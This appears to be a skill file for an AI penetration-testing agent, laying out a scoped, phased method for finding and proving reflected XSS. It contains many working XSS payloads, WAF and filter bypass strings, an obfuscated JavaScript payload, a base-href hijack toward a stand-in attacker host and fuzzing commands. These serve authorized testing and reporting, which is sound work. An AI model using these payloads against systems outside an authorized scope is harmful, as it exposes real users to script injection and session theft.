---
id: reflected-xss
name: Reflected XSS
description: "Reflected cross-site scripting with output-context selection, filter/WAF bypass ladder, multi-reflection, parameter-name reflection, CSP applicability and browser execution proof."
aliases: [reflected-xss, rxss, reflected]
triggers: [reflected xss, reflected cross site scripting, rxss, reflected, query parameter xss, parameter reflection, multi reflection]
route: xss
---

# Reflected XSS

<!-- Authority: AGENTS.md > prioritization.md > this skill. Do not weaken scope, evidence or FP gates. -->
<!-- Scope is REFLECTED only. Stored / blind / DOM-only / post-exploitation → other skills. -->
<!-- Tool watchdog applies: any crawler / fuzzer / nuclei batch > 5 minutes triggers the check below. -->
<!-- OOB uses only the user-provided Collaborator/Interactsh domain. Never self-trigger. -->
<!-- Stop at first proof: execution in a real browser on the responding route. -->
<!-- No destructive payloads: no cookie exfil against real users, no RCE chains. -->

## When to use

User input is returned in the **immediate response**: query string, path segment,
header, body echo, error page, or search result.

Also use when:

- A parameter name (not value) is reflected in the response.
- The same input reflects in multiple places on the same page.
- A filter/WAF blocks `<script>` but not `<svg>`/events.
- `PHP_SELF` / path reflection exists in forms.
- A URL parameter is reflected into `href`/`src`/`action`.

Out of scope (load the listed skill):

- Stored persistence → `stored-xss`
- Blind XSS (callback into admin panel) → `blind-xss`
- DOM-only sinks without server reflection → `dom-xss`
- Deep CSP bypass matrix → `dom-xss` (browser context) or record a coverage gap
- Post-exploitation (RCE, WordPress chain) → use the matching class skill

## Preconditions

- Scope confirmed by `runtime_preflight.py` with explicit `--scope` patterns.
- A browser you control (Chrome DevTools MCP or manual) for execution proof.
- Baseline request/response with a benign canary (raw, timestamped).
- A user-provided Collaborator/Interactsh domain if OOB is needed (rare for
  reflected).
- Stop condition written: first proof of execution on the responding route, then
  stop.
- Tool watchdog armed (see below).

## Tool watchdog (mandatory rule)

Any command running **more than 5 minutes** triggers:

1. Is it producing output? Inspect log, stdout,
   `ps -o pid,etime,pcpu,pmem,cmd -p <pid>`, `lsof -p <pid>`.
2. Is it stuck? No new lines in 60s, CPU ~0%, network idle.
3. **Ask the user before killing.** Report: elapsed, last output line, suspected
   cause, exact kill command.
4. On approval: `SIGTERM`, wait 10s, then `SIGKILL`.
5. Record in `notes/session-bootstrap.md`: tool, start UTC, kill UTC, reason,
   evidence path.

Applies to crawlers, `ffuf`/`kxss`/`dalfox`/`nuclei` batches, custom fuzzers.

## Phase 0 — Identify the output context

Before choosing a payload, identify where the input lands.

| Context | Indicator | Opener | First pick |
| --- | --- | --- | --- |
| HTML body | `<b>INPUT</b>` | `<svg onload=` | `<svg onload=alert(1)>` |
| Quoted attribute | `value="INPUT"` | `"` | `" autofocus onfocus=alert(1)//` |
| Unquoted attribute | `value=INPUT` | space | ` onmouseover=alert(1)//` |
| Attribute, `>` stripped | quoted | event | `" autofocus onfocus=alert(1)//` |
| Tag body (`title`, `textarea`, `script`) | `<title>INPUT</title>` | close tag | `</title><svg onload=alert(1)>` |
| `href` / `src` / `action` | link or form | protocol | `javascript:alert(1)` |
| JS string (single quote) | `var x='INPUT'` | break string | `'-alert(1)-'` |
| JS string (escape) | backslash | double | `\'-alert(1)//` |
| JS logical block | `if/function` | close + inject | `'}alert(1);{'` |
| JS anywhere on page | `<script>…INPUT` | break script | `</script><svg onload=alert(1)>` |
| XML page (`text/xml`) | XML content-type | namespace | `<x:script xmlns:x="http://www.w3.org/1999/xhtml">alert(1)</x:script>` |

Send a **context-appropriate canary** first (e.g., `r4nd0m`), not a generic
`<script>`.

## Phase 1 — Canary and reflection mapping

- [ ] Send a unique canary (`rxss-<rand>`) in each candidate location.
- [ ] Map **every** reflection on the response (body, attributes, JS, error,
      headers).
- [ ] Note the encoding applied at each reflection (raw, HTML-encoded,
      URL-encoded, JS-escaped, JSON-escaped).
- [ ] Note the `Content-Type` of the response — `text/html` is the only
      executable one for classic reflected XSS.
- [ ] Note the `Content-Security-Policy` on the exact responding route.

Sources to test (GET and POST):

- [ ] Query string
- [ ] Path segment / `PHP_SELF`
- [ ] Header (`Referer`, `User-Agent`, `X-Forwarded-*`)
- [ ] Cookie
- [ ] Body (form / JSON / multipart)
- [ ] Parameter **name**
- [ ] Error message / stack trace

## Phase 2 — Payload selection by context

### HTML body

```html
<svg onload=alert(1)> <img src=1 onerror=alert(1)>
```

### Quoted attribute

```text
" autofocus onfocus=alert(1)//
" onmouseover=alert(1)//
```

### Unquoted attribute

```text
 onmouseover=alert(1)//
```

### Tag body (title, textarea, script)

```html
</title><svg onload=alert(1)>
</textarea><svg onload=alert(1)>
</script><svg onload=alert(1)>
```

### URL / href / src / action

```text
javascript:alert(1)
data:text/html,<svg onload=alert(1)>
```

### JS string

```text
'-alert(1)-'
'-alert(1)//'
```

### JS string with escape

```text
\'-alert(1)//
```

### JS logical block

```text
'}alert(1);{'
```

### XML (text/xml, application/xml)

```text
<x:script xmlns:x="http://www.w3.org/1999/xhtml">alert(1)</x:script>
```

### Without event handlers

```html
<form action=javascript:alert(1)><input type=submit>
<form><button formaction=javascript:alert(1)>click
<object data=javascript:alert(1)>
<iframe srcdoc=<svg/o&#x6Eload&equals;alert&lpar;1)&gt;>
<math><brute href=javascript:alert(1)>click
```

## Phase 3 — Multi-reflection

When the same input reflects in multiple places, a single payload can trigger
from all of them.

```text
<!-- Double -->
'onload=alert(1)><svg/1='
'>alert(1)</script><script/1='
*/alert(1)</script><script>/*

<!-- Triple -->
*/alert(1)">'onload="/*<svg/1='
`-alert(1)">'onload="`<svg/1='
*/</script>'>alert(1)/*<script/1='

<!-- Two parameters (p= and q=) -->
p=<svg/1='&q='onload=alert(1)>
```

- [ ] Map every reflection point before crafting the polyglot.
- [ ] One payload, verify each reflection's contribution.
- [ ] Log the exact URL.

## Phase 4 — Filter / WAF bypass ladder (one variable at a time)

### Tag mutation

```text
<ScRipt>alert(1)</ScRipt>
</script/x>
<script
<%00iframe
<svg/onload=alert(1)>
```

### Fragmented injection (strip-tags bypass)

```text
"o<x>nmouseover=alert<x>(1)//
"autof<x>ocus o<x>nfocus=alert<x>(1)//
```

### Parameter-name reflection (WAF checks value, not name)

```text
?"></script><base%20c%3D=href%3Dhttps:\mysite>
```

### Encoding chains

```text
%253C    → double-encoded <
%26lt;   → HTML entity double-encoding
<%00h2   → null byte
%0d%0a   → CRLF inside tag
```

Sequence: reflect → observe encoding → identify filter logic → mutate one
variable.

### No-space / no-quote variants

```text
<svg/onload=alert(1)>
<svg/onload=confirm(1)>
<svg/onload=(((confirm(1))))>
```

### Non-alphanumeric (only if alphanumeric is filtered)

```text
Ð=[],Ř=+!+Ð,ˍ=Ř+Ř+Ř,Š=!!Ð+Ð,Ť=!Ð+Ð,Ǎ=(!Ð+{})[Ř+[+Ð]],Č=(Ð+{})[Ř],Ȟ=Š[Ř],Ě=Š[+Ð],_=Ť[ˍ]+Č+Ȟ+Ě,ǰ=Ð[_]+Ð,š=Ð[Ð]+Ð,Ð[_][Ǎ+Č+(š)[Ř]+Ť[ˍ]+Ě+Ȟ+(š)[+Ð]+Ǎ+Ě+Č+Ȟ](Ť[Ř]+Ť[Ř+Ř]+Š[ˍ]+Ȟ+Ě+ǰ[Ř+[ˍ]]+ǰ[Ř+[ˍ+Ř]])()
```

### Blacklist check

- [ ] Does `<svg>` work? `<ScRiPt>`? `<script` (no close)?
- [ ] Note: the same filter likely exists elsewhere — chase it across the app.
- [ ] If a filter exists, a vulnerability exists (developer tried to patch). Keep
      chasing.

## Phase 5 — CSP applicability

Only check CSP on the exact responding route that reflects your input.

- [ ] `Content-Security-Policy` header present?
- [ ] `script-src` allows your payload's origin / `'unsafe-inline'` /
      `'unsafe-eval'`?
- [ ] `default-src` applies?
- [ ] `base-uri` restricted? (unrestricted → `<base href="https://attacker/">`
      may hijack relative scripts)
- [ ] CSP report-only? (does not block)

If CSP blocks the payload:

- [ ] Note the block, do not pivot to full CSP-bypass matrix here.
- [ ] Load `dom-xss` for JSONP, AngularJS CDN, base-uri and unsafe-eval
      exceptions.
- [ ] A reflected XSS blocked by CSP is still a finding, but severity is lower —
      record the exact directive.

## Phase 6 — Browser execution proof

- [ ] Open the exact URL in a real browser (Chrome DevTools MCP or manual).
- [ ] Confirm the payload executes (console log, alert, DOM change).
- [ ] Capture console output and DOM state.
- [ ] Screenshot the browser (address bar + console + DOM).
- [ ] Repeat twice from a clean session.

### Reflected-only automation (bounded)

Any of these, bounded, log every batch:

```text
cat endpoints.txt | qsreplace '"><img src=x onerror=alert(1)>' | tee xss_fuzz.txt
cat xss_fuzz.txt | kxss | tee possible_xss.txt
dalfox url https://target/path?q=FUZZ --mining-dom --waf-evasion
nuclei -t xss-reflected.yaml -l endpoints.txt -o xss.txt
```

- [ ] Do not run these as blind crawls at volume; scope the endpoint list.
- [ ] Watchdog applies.
- [ ] Verify each automated hit manually before claiming.

## High-value signals

- Reflection executes in an authenticated or admin view.
- Payload survives sanitization and executes without interaction.
- CSP absent or bypassable on the responding route.
- Token or session data reachable from the execution context.
- Parameter name reflected while the value is filtered.
- Multi-reflection polyglot triggers from several points.
- Filter present on the same param name elsewhere in the app.

## Evidence

- Exact input, exact output location, browser and UTC timestamp.
- Screenshot plus DOM/console proof.
- Minimal payload that demonstrates execution without harming users.
- Response headers (including CSP) for the exact responding route.
- For multi-reflection: the URL + reflection map.
- For parameter-name reflection: the raw request.
- One-sentence impact statement and stop point.
- Redact cookies, tokens, PII; keep raw locally.

## False positives

- Payload HTML-encoded in the actual sink.
- Reflection only in JSON or a non-executing content type (`application/json`).
- CSP blocks execution and no bypass exists (record as lower-severity).
- Self-XSS requiring the victim to paste the payload.
- WAF block page mistaken for reflection.
- Reflection in a `<textarea>` or `<title>` where the payload is inert without a
  close tag.
- Reflection in an attribute the browser does not execute (e.g., `data-*`
  unless a JS sink reads it).
- DOM-only execution with no server reflection (out of scope for this skill).
- Reflected payload that requires a header the victim's browser never sends
  (e.g., custom `X-*` set only by the attacker's proxy).

## Learning engine hooks (optional, recommended)

`during_testing` signals: `reflected_context_html`, `reflected_context_attr`,
`reflected_context_js`, `reflected_context_url`, `multi_reflection`,
`parameter_name_reflected`, `filter_present_same_param`,
`csp_blocks_payload`, `waf_bypass_success`, `browser_execution_confirmed`.

`after_finding` severity calibrated by `prioritization.md`; non-confirmed capped
at P2.

## Promotion & FP gate

- Never promote past OBSERVATION without reproducing twice from a clean session.
- Apply the ten-question FP gate in `prioritization.md` §17.3 before any report.
- Stop at the first proof of execution on the responding route.
- No destructive payloads: no real cookie exfil, no RCE chains.
- No high-volume fuzzing; bounded endpoint lists, log every batch.
- Verify every automated hit manually before claiming.

## Reporting

State the context, the missing output encoding, the delivery vector and the
impact. Include the exact input, exact output location, response headers (CSP),
and browser execution proof. For parameter-name reflection, include the raw
request. Recommend context-aware output encoding and a strict CSP. If CSP
blocked the payload, note the exact directive and mark severity accordingly.
